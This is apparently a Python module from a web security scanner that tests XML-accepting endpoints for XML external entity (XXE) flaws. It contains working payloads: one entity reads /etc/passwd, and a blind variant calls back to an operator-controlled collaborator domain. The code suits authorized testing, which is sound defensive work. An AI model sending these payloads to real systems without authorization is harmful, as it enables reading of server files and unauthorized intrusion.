"""XML external entity (XXE) — targeted, non-destructive.

XXE only exists where the server parses XML, so this module does not spray XML
at everything. It selects endpoints with XML affinity (an ``.xml``/SOAP/WSDL-ish
path, or a POST form that could take a body) and sends one XML document whose
external entity resolves a local file. If the response reflects that file's
contents the bug is confirmed in-band — the same deterministic oracle as a local
file read. With ``--oast`` it also sends a blind variant whose entity points at
the operator's collaborator. The file read is benign (``/etc/passwd``) and no
data is modified.
"""

from __future__ import annotations

import secrets
from urllib.parse import urlparse

from reconic.core.model import Finding, Target
from reconic.core.transport import Transport
from reconic.modules import register
from reconic.modules.base import Module

# Path hints that a server speaks XML/SOAP.
_XML_HINTS = ("xml", "soap", "wsdl", "rss", "atom", "feed", "/ws/", "/services/")
_PASSWD = "root:x:0:0:"
_MAX_TARGETS = 8

_INBAND_XML = (
    '<?xml version="1.0"?>\n'
    '<!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>\n'
    "<r>&xxe;</r>"
)


def _blind_xml(token: str, oast: str) -> str:
    return (
        '<?xml version="1.0"?>\n'
        f'<!DOCTYPE r [<!ENTITY xxe SYSTEM "http://{token}.{oast}/x">]>\n'
        "<r>&xxe;</r>"
    )


def xml_affinity(url: str) -> bool:
    low = urlparse(url).path.lower()
    return low.endswith(".xml") or any(h in low for h in _XML_HINTS)


def passwd_reflected(body: str) -> bool:
    return bool(body) and _PASSWD in body


@register
class XxeModule(Module):
    name = "xxe"
    description = "XML external entity on XML-speaking endpoints (in-band + --oast)"
    order = 76
    needs_transport = True

    async def run(self, target: Target, transport: Transport | None) -> None:
        assert transport is not None
        host = urlparse(target.base_url).netloc

        candidates: list[str] = []
        seen: set[str] = set()
        for kind in ("endpoint", "js_endpoint", "live_host"):
            for f in target.of_kind(kind):
                url = f.value
                if not url.startswith("http"):
                    continue
                if urlparse(url).netloc != host:
                    continue
                is_form_post = f.data.get("method", "").lower() == "post"
                if (xml_affinity(url) or is_form_post) and url not in seen:
                    seen.add(url)
                    candidates.append(url)
        candidates = candidates[:_MAX_TARGETS]
        if not candidates:
            return

        oast = self.settings.oast_domain
        headers = {"Content-Type": "application/xml"}
        probes: list[tuple[str, str]] = []

        for url in candidates:
            resp = await transport.request("POST", url, content=_INBAND_XML,
                                           headers=headers)
            if resp is not None and passwd_reflected(getattr(resp, "text", "") or ""):
                target.add(Finding(
                    module=self.name, kind="xxe", value=url,
                    data={"note": "External entity resolved /etc/passwd and its "
                                  "contents were returned — confirmed XXE."},
                    severity="critical"))
                continue

            if oast:
                token = f"x{secrets.token_hex(4)}"
                await transport.request("POST", url, headers=headers,
                                        content=_blind_xml(token, oast))
                probes.append((token, url))

        if probes:
            mapping = "; ".join(f"{t}→{urlparse(u).path}" for t, u in probes)
            target.add(Finding(
                module=self.name, kind="xxe_probe",
                value=f"{len(probes)} blind XXE probe(s) sent to *.{oast}",
                data={"note": "A callback confirms blind XXE; the token names the "
                              "endpoint.", "tokens": mapping},
                severity="info"))
